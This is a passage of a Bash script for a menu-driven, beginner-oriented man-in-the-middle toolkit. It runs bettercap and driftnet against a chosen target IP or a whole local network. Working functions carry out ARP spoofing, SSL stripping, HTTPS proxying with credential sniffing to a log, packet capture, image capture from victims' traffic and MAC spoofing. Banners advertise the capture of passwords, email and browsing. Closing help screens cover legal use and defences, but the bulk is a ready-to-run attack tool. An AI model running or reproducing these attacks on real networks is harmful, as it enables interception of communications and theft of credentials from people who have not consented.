    LOGFILE="/tmp/mitm_$(date +%s).log"
    echo -e "${GREEN}[✓] Logging to: $LOGFILE${RESET}"
    echo -e "${CYAN}[*] Target: $target | Interface: $iface${RESET}"
    echo -e "${DIM}    All captured data will be saved here${RESET}"
    echo -e "${RED}[!] Press Ctrl+C to stop${RESET}"
    echo ""
    
    # Bettercap 1.x syntax - Full MITM with proxy and sniffer
    bettercap -I "$iface" -T "$target" -G "$gateway" \
        --proxy --proxy-https \
        --sniffer --sniffer-output "$LOGFILE" \
        --full-duplex \
        --log /tmp/bettercap.log \
        2>&1 || {
        echo -e "${RED}[!] Bettercap failed! Check your configuration.${RESET}"
        read -p "Press ENTER to continue..."
    }
}

# SSL Strip attack with beginner explanation
attack_sslstrip() {
    echo ""
    echo -e "${PURPLE}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${PURPLE}║                    📚 SSL STRIPPING - HOW IT WORKS                         ║${RESET}"
    echo -e "${PURPLE}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${PURPLE}║${WHITE}  WHAT IS SSL/HTTPS?                                                      ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • SSL/TLS encrypts data between browser and website                     ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • HTTPS = HTTP + SSL (the padlock in your browser)                      ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Normally protects passwords, credit cards, private data               ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${YELLOW}  HOW SSL STRIPPING WORKS:${RESET}                                                ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  1. Victim tries to visit https://bank.com                               ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  2. YOU intercept and connect to bank.com over HTTPS                     ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  3. YOU serve the page to victim over HTTP (unencrypted)                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  4. Victim sees the site normally but without encryption                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  [Victim] ←HTTP→ [YOU] ←HTTPS→ [Real Website]                            ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}    (not secure)      (secure connection)                                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RED}  LIMITATIONS:${RESET}                                                             ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Modern browsers show warnings for HTTP sites                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • HSTS (HTTP Strict Transport Security) blocks this                     ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Works best on older/less secure websites                              ${PURPLE}║${RESET}"
    echo -e "${PURPLE}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${RED}[☠️] INITIATING SSL STRIP ATTACK...${RESET}"
    echo ""
    
    # Check if bettercap is installed
    if ! check_tool "bettercap"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if target is set
    if ! check_target; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    enable_forwarding
    
    echo -e "${CYAN}[*] Downgrading HTTPS connections to HTTP...${RESET}"
    echo -e "${CYAN}[*] Target: $target | Interface: $iface${RESET}"
    echo -e "${DIM}    Victim's 'secure' connections will now be readable${RESET}"
    echo -e "${RED}[!] Press Ctrl+C to stop${RESET}"
    echo ""
    
    # Bettercap 1.x syntax - SSL Strip
    bettercap -I "$iface" -T "$target" -G "$gateway" \
        --proxy --proxy-https \
        --full-duplex \
        2>&1 || {
        echo -e "${RED}[!] Bettercap failed! Check your configuration.${RESET}"
        read -p "Press ENTER to continue..."
    }
}

# Packet Sniffer with beginner explanation
attack_sniff() {
    echo ""
    echo -e "${PURPLE}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${PURPLE}║                    📚 PACKET SNIFFING - HOW IT WORKS                       ║${RESET}"
    echo -e "${PURPLE}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${PURPLE}║${WHITE}  WHAT IS PACKET SNIFFING?                                                ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  Network traffic is sent in 'packets' - small chunks of data.           ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  Sniffing captures these packets to analyze what's being sent.          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${YELLOW}  COMMON PACKET FILTERS:${RESET}                                                  ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • tcp port 80   - HTTP web traffic                                      ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • tcp port 443  - HTTPS traffic (encrypted)                             ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • tcp port 21   - FTP file transfers                                    ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • udp           - All UDP traffic (DNS, gaming)                         ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • icmp          - Ping requests/responses                               ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RED}  WHAT YOU CAN CAPTURE:${RESET}                                                   ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Unencrypted passwords and credentials                                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Website URLs being visited                                            ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Email content (if unencrypted)                                        ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • File transfers and downloads                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${CYAN}[📡] STARTING PACKET SNIFFER...${RESET}"
    echo ""
    
    # Check if bettercap is installed
    if ! check_tool "bettercap"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    LOGFILE="/tmp/sniff_$(date +%s).pcap"
    
    echo -e "${GREEN}[?]${WHITE} Filter packets? ${DIM}(examples: tcp port 80, udp, icmp)${RESET}"
    echo -e "    ${DIM}Press ENTER for all traffic:${RESET}"
    read -r filter
    
    enable_forwarding
    
    echo -e "${GREEN}[✓] Saving to: $LOGFILE${RESET}"
    echo -e "${CYAN}[*] Interface: $iface${RESET}"
    echo -e "${DIM}    Open this file with Wireshark to analyze captured packets${RESET}"
    echo -e "${RED}[!] Press Ctrl+C to stop${RESET}"
    echo ""
    
    # Build the bettercap command based on filter
    local filter_cmd=""
    if [ -n "$filter" ]; then
        filter_cmd="set net.sniff.filter $filter;"
    fi
    
    # Bettercap 1.x syntax - Packet Sniffer
    if [ -n "$target" ] && [ "$target" != "all" ]; then
        bettercap -I "$iface" -T "$target" -G "$gateway" \
            --sniffer --sniffer-output "$LOGFILE" \
            --full-duplex \
            2>&1 || {
            echo -e "${RED}[!] Bettercap failed! Check your configuration.${RESET}"
            read -p "Press ENTER to continue..."
        }
    else
        bettercap -I "$iface" \
            --sniffer --sniffer-output "$LOGFILE" \
            2>&1 || {
            echo -e "${RED}[!] Bettercap failed! Check your configuration.${RESET}"
            read -p "Press ENTER to continue..."
        }
    fi
}

# MAC Changer
change_mac() {
    echo ""
    echo -e "${CYAN}[🔄] MAC ADDRESS CHANGER${RESET}"
    echo ""
    
    # Check if macchanger is installed
    if ! check_tool "macchanger"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    current_mac=$(ip link show "$iface" | grep ether | awk '{print $2}')
    echo -e "${WHITE}Current MAC: ${CYAN}$current_mac${RESET}"
    echo -e "${WHITE}Interface: ${CYAN}$iface${RESET}"
    echo ""
    
    echo -e "${GREEN}[?]${WHITE} Options:${RESET}"
    echo -e "    ${WHITE}[1]${DIM} Random MAC${RESET}"
    echo -e "    ${WHITE}[2]${DIM} Custom MAC${RESET}"
    echo -e "    ${WHITE}[3]${DIM} Restore Original${RESET}"
    read -r mac_option
    
    echo -e "${YELLOW}[*] Bringing interface down...${RESET}"
    ip link set "$iface" down 2>/dev/null || {
        echo -e "${RED}[!] Failed to bring interface down!${RESET}"
        read -p "Press ENTER to continue..."
        return
    }
    
    case $mac_option in
        1)
            macchanger -r "$iface" 2>&1 || {
                echo -e "${RED}[!] Failed to change MAC!${RESET}"
            }
            ;;
        2)
            echo -e "${GREEN}[?]${WHITE} Enter new MAC (XX:XX:XX:XX:XX:XX):${RESET}"
            read -r new_mac
            if [[ ! "$new_mac" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]; then
                echo -e "${RED}[!] Invalid MAC format! Use XX:XX:XX:XX:XX:XX${RESET}"
                ip link set "$iface" up
                read -p "Press ENTER to continue..."
                return
            fi
            macchanger -m "$new_mac" "$iface" 2>&1 || {
                echo -e "${RED}[!] Failed to change MAC!${RESET}"
            }
            ;;
        3)
            macchanger -p "$iface" 2>&1 || {
                echo -e "${RED}[!] Failed to restore MAC!${RESET}"
            }
            ;;
        *)
            echo -e "${RED}[!] Invalid option!${RESET}"
            ;;
    esac
    
    echo -e "${YELLOW}[*] Bringing interface up...${RESET}"
    ip link set "$iface" up
    
    new_mac=$(ip link show "$iface" | grep ether | awk '{print $2}')
    echo -e "${GREEN}[✓] New MAC: ${WHITE}$new_mac${RESET}"
    read -p "Press ENTER to continue..."
}

# Image Capture
capture_images() {
    echo ""
    echo -e "${CYAN}[🖼️] IMAGE CAPTURE MODE${RESET}"
    echo ""
    
    # Check if driftnet is installed
    if ! check_tool "driftnet"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if bettercap is installed
    if ! check_tool "bettercap"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if target is set
    if ! check_target; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    IMG_DIR="/tmp/captured_images_$(date +%s)"
    mkdir -p "$IMG_DIR"
    
    enable_forwarding
    
    echo -e "${GREEN}[✓] Images will be saved to: $IMG_DIR${RESET}"
    echo -e "${CYAN}[*] Target: $target | Interface: $iface${RESET}"
    echo -e "${RED}[!] Press Ctrl+C to stop${RESET}"
    echo ""
    
    # Start ARP spoof in background (bettercap 1.x syntax)
    bettercap -I "$iface" -T "$target" -G "$gateway" --full-duplex --no-discovery -S ARP &
    BETTERCAP_PID=$!
    
    # Give bettercap time to start
    sleep 2
    
    # Run driftnet
    driftnet -i "$iface" -d "$IMG_DIR" -a 2>&1 || {
        echo -e "${RED}[!] Driftnet failed! Check if interface is correct.${RESET}"
    }
    
    # Cleanup
    kill $BETTERCAP_PID 2>/dev/null
    
    # Count captured images
    IMG_COUNT=$(ls -1 "$IMG_DIR" 2>/dev/null | wc -l)
    echo -e "${GREEN}[✓] Captured $IMG_COUNT images to: $IMG_DIR${RESET}"
    read -p "Press ENTER to continue..."
}

# Reset network
reset_network() {
    echo ""
    echo -e "${YELLOW}[*] Resetting network configuration...${RESET}"
    
    disable_forwarding
    
    # Kill attack processes
    pkill -f bettercap 2>/dev/null
    pkill -f arpspoof 2>/dev/null
    pkill -f driftnet 2>/dev/null
    pkill -f hping3 2>/dev/null
    
    # Flush ARP cache
    ip -s -s neigh flush all 2>/dev/null
    
    echo -e "${GREEN}[✓] Network reset complete!${RESET}"
    echo ""
    read -p "Press ENTER to continue..."
}

# Comprehensive Help/Learning function
show_help() {
    clear
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                    📚 BEGINNER'S LEARNING CENTER 📚                        ║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}Select a topic to learn more:${RESET}"
    echo ""
    echo -e "${GREEN}[1]${WHITE} 🌐 Network Basics (IP, MAC, Gateway, Subnet)${RESET}"
    echo -e "${GREEN}[2]${WHITE} 🎭 Understanding MITM Attacks${RESET}"
    echo -e "${GREEN}[3]${WHITE} 📡 How Scanning Works${RESET}"
    echo -e "${GREEN}[4]${WHITE} � SSL/TLS and Encryption${RESET}"
    echo -e "${GREEN}[5]${WHITE} ⚠️  Legal & Ethical Guidelines${RESET}"
    echo -e "${GREEN}[6]${WHITE} 🛡️  How to Defend Against These Attacks${RESET}"
    echo -e "${GREEN}[0]${WHITE} ↩️  Return to Main Menu${RESET}"
    echo ""
    read -r help_choice
    
    case $help_choice in
        1) show_network_basics ;;
        2) show_mitm_guide ;;
        3) show_scanning_guide ;;
        4) show_ssl_guide ;;
        5) show_legal_guide ;;
        6) show_defense_guide ;;
        0|*) return ;;
    esac
}

show_network_basics() {
    clear
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                       🌐 NETWORK BASICS 101                                ║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}IP ADDRESS:${RESET}"
    echo -e "  • Like a home address for your device on the network"
    echo -e "  • Example: 192.168.1.105"
    echo -e "  • Private IPs (local): 192.168.x.x, 10.x.x.x, 172.16.x.x"
    echo -e "  • Public IPs: Everything else (your internet IP)"
    echo ""
    echo -e "${YELLOW}MAC ADDRESS:${RESET}"
    echo -e "  • Unique hardware identifier for network cards"
    echo -e "  • Example: AA:BB:CC:DD:EE:FF"
    echo -e "  • First 3 pairs identify the manufacturer"
    echo -e "  • Can be spoofed (changed) for anonymity"
    echo ""
    echo -e "${YELLOW}GATEWAY/ROUTER:${RESET}"
    echo -e "  • Your door to the internet"
    echo -e "  • Usually the first or last IP in your range (e.g., 192.168.1.1)"
    echo -e "  • All internet traffic goes through it"
    echo ""
    echo -e "${YELLOW}SUBNET:${RESET}"
    echo -e "  • Defines the range of IPs in your network"
    echo -e "  • /24 means 256 addresses (192.168.1.0 - 192.168.1.255)"
    echo -e "  • Subnet mask 255.255.255.0 = /24"
    echo ""
    read -p "Press ENTER to continue..."
    show_help
}

show_mitm_guide() {
    clear
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                    🎭 MAN-IN-THE-MIDDLE ATTACKS                            ║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}WHAT IS MITM?${RESET}"
    echo -e "  An attacker secretly positions themselves between two parties,"
    echo -e "  intercepting and possibly altering their communication."
    echo ""
    echo -e "${YELLOW}NORMAL COMMUNICATION:${RESET}"
    echo -e "  [Victim] ←────────────────────→ [Router] ←→ [Internet]"
    echo ""
    echo -e "${YELLOW}MITM ATTACK:${RESET}"
    echo -e "  [Victim] ←→ [ATTACKER] ←→ [Router] ←→ [Internet]"
    echo -e "                  ↓"
    echo -e "           (sees everything)"
    echo ""
    echo -e "${YELLOW}TYPES OF MITM ATTACKS:${RESET}"
    echo -e "${GREEN}  1. ARP Spoofing:${RESET} Tricks devices about who the router is"
    echo -e "${GREEN}  2. DNS Spoofing:${RESET} Redirects websites to fake servers"
    echo -e "${GREEN}  3. SSL Stripping:${RESET} Downgrades secure connections"
    echo -e "${GREEN}  4. Session Hijacking:${RESET} Steals login sessions"
    echo ""
    echo -e "${RED}DETECTION SIGNS:${RESET}"
    echo -e "  • Websites loading slower than usual"
    echo -e "  • SSL certificate warnings"
    echo -e "  • Sites showing HTTP instead of HTTPS"
    echo ""
    read -p "Press ENTER to continue..."
    show_help
}

show_scanning_guide() {
    clear
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                       📡 NETWORK SCANNING GUIDE                            ║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}SCAN TYPES:${RESET}"
    echo ""
    echo -e "${GREEN}  1. PING SCAN (-sn):${RESET}"
    echo -e "     • Discovers which hosts are alive"
    echo -e "     • Doesn't scan ports - just checks if online"
    echo -e "     • Fast and non-intrusive"
    echo -e "     • Command: nmap -sn 192.168.1.0/24"
    echo ""
    echo -e "${GREEN}  2. PORT SCAN (-sS):${RESET}"
    echo -e "     • Finds open services on a device"
    echo -e "     • SYN scan - stealthy, doesn't complete connections"
    echo -e "     • Command: nmap -sS 192.168.1.100"
    echo ""
    echo -e "${GREEN}  3. VERSION SCAN (-sV):${RESET}"
    echo -e "     • Identifies what software is running"
    echo -e "     • Helps find vulnerable versions"
    echo -e "     • Command: nmap -sV 192.168.1.100"
    echo ""
    echo -e "${GREEN}  4. OS DETECTION (-O):${RESET}"
    echo -e "     • Tries to identify the operating system"
    echo -e "     • Requires root privileges"
    echo -e "     • Command: nmap -O 192.168.1.100"
    echo ""
    echo -e "${YELLOW}COMMON PORTS TO KNOW:${RESET}"
    echo -e "  21=FTP, 22=SSH, 23=Telnet, 25=SMTP, 53=DNS"
    echo -e "  80=HTTP, 443=HTTPS, 3306=MySQL, 3389=RDP"
    echo ""
    read -p "Press ENTER to continue..."
    show_help
}

show_ssl_guide() {
    clear
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                       🔐 SSL/TLS ENCRYPTION                                ║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}WHAT IS SSL/TLS?${RESET}"
    echo -e "  • SSL (Secure Sockets Layer) - older, deprecated"
    echo -e "  • TLS (Transport Layer Security) - current standard"
    echo -e "  • Encrypts data between your browser and websites"
    echo -e "  • The padlock icon = TLS is working"
    echo ""
    echo -e "${YELLOW}HOW HTTPS WORKS:${RESET}"
    echo -e "  1. Browser connects to https://bank.com"
    echo -e "  2. Server sends its SSL certificate"
    echo -e "  3. Browser verifies certificate is valid"
    echo -e "  4. Both agree on encryption keys"
    echo -e "  5. All data is now encrypted"
    echo ""
    echo -e "${YELLOW}WHY SSL STRIPPING WORKS:${RESET}"
    echo -e "  The attacker acts as a proxy:"
    echo -e "  [Victim] ←HTTP→ [Attacker] ←HTTPS→ [Server]"
    echo -e "  Victim thinks they're secure, but they're not!"
    echo ""
    echo -e "${YELLOW}PROTECTION (HSTS):${RESET}"
    echo -e "  HTTP Strict Transport Security forces HTTPS"
    echo -e "  Browser remembers to always use HTTPS"
    echo -e "  Makes SSL stripping much harder"
    echo ""
    read -p "Press ENTER to continue..."
    show_help
}

show_legal_guide() {
    clear
    echo -e "${RED}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${RED}║                     ⚠️  LEGAL & ETHICAL GUIDELINES ⚠️                        ║${RESET}"
    echo -e "${RED}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}⚖️  THE LAW:${RESET}"
    echo -e "  Unauthorized access to computer systems is ILLEGAL worldwide."
    echo -e "  This includes networks you don't own or have permission to test."
    echo ""
    echo -e "${YELLOW}✅ LEGAL USE CASES:${RESET}"
    echo -e "  • Testing your own home network"
    echo -e "  • Authorized penetration testing (with written permission)"
    echo -e "  • Educational lab environments"
    echo -e "  • CTF (Capture The Flag) competitions"
    echo ""
    echo -e "${RED}❌ ILLEGAL USE CASES:${RESET}"
    echo -e "  • Attacking networks without permission"
    echo -e "  • Intercepting others' communications"
    echo -e "  • Disrupting services (DoS attacks)"
    echo -e "  • Stealing credentials or data"
    echo ""
    echo -e "${YELLOW}📝 BEST PRACTICES:${RESET}"
    echo -e "  • Always get WRITTEN permission before testing"
    echo -e "  • Document everything you do"
    echo -e "  • Report vulnerabilities responsibly"
    echo -e "  • Never test on production systems"
    echo ""
    echo -e "${RED}PENALTIES can include:${RESET}"
    echo -e "  • Heavy fines"
    echo -e "  • Prison time"
    echo -e "  • Permanent criminal record"
    echo ""
    read -p "Press ENTER to continue..."
    show_help
}

show_defense_guide() {
    clear
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                    🛡️  HOW TO DEFEND AGAINST ATTACKS                       ║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${YELLOW}AGAINST ARP SPOOFING:${RESET}"
    echo -e "  • Use static ARP entries for important hosts"
    echo -e "  • Enable Dynamic ARP Inspection on switches"
    echo -e "  • Use VPN - encrypts all traffic"
    echo -e "  • Monitor for ARP cache changes (arpwatch)"
    echo ""
    echo -e "${YELLOW}AGAINST DNS SPOOFING:${RESET}"
    echo -e "  • Use DNS over HTTPS (DoH)"
    echo -e "  • Use DNS over TLS (DoT)"
    echo -e "  • Use DNSSEC-enabled resolvers"
    echo -e "  • Verify SSL certificates carefully"
    echo ""
    echo -e "${YELLOW}AGAINST SSL STRIPPING:${RESET}"
    echo -e "  • Always check for HTTPS and padlock"
    echo -e "  • Use browser extensions like HTTPS Everywhere"
    echo -e "  • Enable HSTS on your servers"
    echo -e "  • Don't ignore certificate warnings!"
    echo ""
    echo -e "${YELLOW}AGAINST DoS ATTACKS:${RESET}"
    echo -e "  • Use rate limiting"
    echo -e "  • Implement SYN cookies"
    echo -e "  • Use CDN/DDoS protection services"
    echo -e "  • Keep systems updated"
    echo ""
    echo -e "${YELLOW}GENERAL BEST PRACTICES:${RESET}"
    echo -e "  • Always use VPN on public networks"
    echo -e "  • Keep software updated"
    echo -e "  • Use strong, unique passwords"
    echo -e "  • Enable 2FA where possible"
    echo ""
    read -p "Press ENTER to continue..."
    show_help
}

# ===============================================
#                  MAIN PROGRAM
# ===============================================

# Show banner
show_banner

# Auto-detect network
detect_network

# Set defaults
iface="${DEFAULT_IFACE:-wlan0}"
gateway="${DEFAULT_GW:-192.168.1.1}"
target=""

# Function to quick select target (called when needed)
quick_select_target() {
    echo ""
    echo -e "${CYAN}╔═══════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                    🎯 QUICK TARGET SELECTION                       ║${RESET}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${WHITE}  Current Settings:${RESET}"
    echo -e "${GREEN}    Interface: ${WHITE}$iface${RESET}"
    echo -e "${GREEN}    Gateway:   ${WHITE}$gateway${RESET}"
    echo -e "${GREEN}    Target:    ${WHITE}${target:-Not Set}${RESET}"
    echo ""
    echo -e "${YELLOW}  [1]${WHITE} Scan network and select target${RESET}"
    echo -e "${YELLOW}  [2]${WHITE} Enter target IP manually${RESET}"
    echo -e "${YELLOW}  [3]${WHITE} Target entire network (all)${RESET}"
    echo -e "${YELLOW}  [4]${WHITE} Change interface${RESET}"
    echo -e "${YELLOW}  [5]${WHITE} Change gateway${RESET}"
    echo -e "${YELLOW}  [0]${WHITE} Back to menu${RESET}"
    echo ""
    echo -e "${GREEN}[?]${WHITE} Select option: ${RESET}\c"
    read -r opt
    
    case $opt in
        1)
            NETWORK_RANGE="${NETWORK_RANGE:-192.168.1.0/24}"
            scan_network
            echo ""
            echo -e "${GREEN}[?]${WHITE} Enter target IP from above: ${RESET}\c"
            read -r target
            echo -e "${GREEN}[✓] Target set to: ${WHITE}$target${RESET}"
            ;;
        2)
            echo -e "${GREEN}[?]${WHITE} Enter target IP: ${RESET}\c"
            read -r target
            echo -e "${GREEN}[✓] Target set to: ${WHITE}$target${RESET}"
            ;;
        3)
            target="all"
            echo -e "${GREEN}[✓] Target set to: ${WHITE}entire network${RESET}"
            ;;
        4)
            echo -e "${GREEN}[?]${WHITE} Enter interface name: ${RESET}\c"
            read -r iface
            echo -e "${GREEN}[✓] Interface set to: ${WHITE}$iface${RESET}"
            ;;
        5)
            echo -e "${GREEN}[?]${WHITE} Enter gateway IP: ${RESET}\c"
            read -r gateway
            echo -e "${GREEN}[✓] Gateway set to: ${WHITE}$gateway${RESET}"
            ;;
        0|*)
            return
            ;;
    esac
    echo ""
    read -p "Press ENTER to continue..."
}

# Function to ensure target is set before attack
ensure_target() {
    if [ -z "$target" ]; then
        echo ""
        echo -e "${YELLOW}[!] No target configured yet!${RESET}"
        echo -e "${GREEN}[?]${WHITE} Enter target IP (or 'scan' to discover devices): ${RESET}\c"
        read -r target
        if [ "$target" = "scan" ]; then
            NETWORK_RANGE="${NETWORK_RANGE:-192.168.1.0/24}"
            scan_network
            echo -e "${GREEN}[?]${WHITE} Enter target IP: ${RESET}\c"
            read -r target
        fi
        echo -e "${GREEN}[✓] Target set to: ${WHITE}$target${RESET}"
        echo ""
    fi
}

# Main loop - Menu first!
while true; do
    echo ""
    show_menu
    
    # Show current target status
    if [ -n "$target" ]; then
        echo -e "${DIM}    Current target: ${WHITE}$target${DIM} | Interface: ${WHITE}$iface${DIM} | Gateway: ${WHITE}$gateway${RESET}"
    else
        echo -e "${DIM}    No target set - Press ${WHITE}[T]${DIM} to configure target${RESET}"
    fi
    echo ""
    echo -e "${RED}➤ ${RESET}\c"
    read -r choice
    
    case $choice in
        1) 
            NETWORK_RANGE="${NETWORK_RANGE:-192.168.1.0/24}"
            scan_network 
            echo ""
            echo -e "${GREEN}[?]${WHITE} Set target from scan? (enter IP or press ENTER to skip): ${RESET}\c"
            read -r new_target
            [ -n "$new_target" ] && target="$new_target" && echo -e "${GREEN}[✓] Target set to: ${WHITE}$target${RESET}"
            read -p "Press ENTER to continue..."
            ;;
        2) 
            ensure_target
            attack_arp 
            ;;
        3) 
            ensure_target
            attack_dns 
            ;;
        4) 
            ensure_target
            attack_full_mitm 
            ;;
        5) 
            ensure_target
            attack_sslstrip 
            ;;
        6) 
            ensure_target
            attack_sniff 
            ;;
        8) change_mac ;;
        9) 
            ensure_target
            capture_images 
            ;;
        t|T) quick_select_target ;;
        s|S) configure_target ;;
        c|C) 
            check_deps 
            read -p "Press ENTER to continue..."
            ;;
        h|H) show_help ;;
        r|R) reset_network ;;
        q|Q) cleanup ;;
        *)
            echo -e "${RED}[!] Invalid option. Try again.${RESET}"
            echo -e "${DIM}    Type 'H' for help, 'T' for quick target setup${RESET}"
            ;;
    esac
done